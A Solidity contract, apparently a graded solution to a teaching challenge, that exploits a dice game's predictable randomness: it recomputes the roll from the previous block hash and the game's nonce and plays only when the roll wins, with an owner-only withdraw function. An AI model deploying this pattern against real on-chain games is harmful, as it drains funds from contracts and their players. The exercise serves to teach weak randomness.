pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    //////////////////////
    /// State Variables //
    //////////////////////

    uint256 private constant ROLL_COST = 0.002 ether;
    DiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    receive() external payable {}

    function riggedRoll() external {
        uint256 balance = address(this).balance;
        if (balance < ROLL_COST) revert NotEnoughETH(ROLL_COST, balance);

        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;
        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: ROLL_COST }();
    }

    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 balance = address(this).balance;
        if (_amount > balance) revert InsufficientBalance(_amount, balance);
        require(_addr != address(0), "Invalid address");

        (bool success, ) = _addr.call{ value: _amount }("");
        require(success, "Transfer failed");
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}
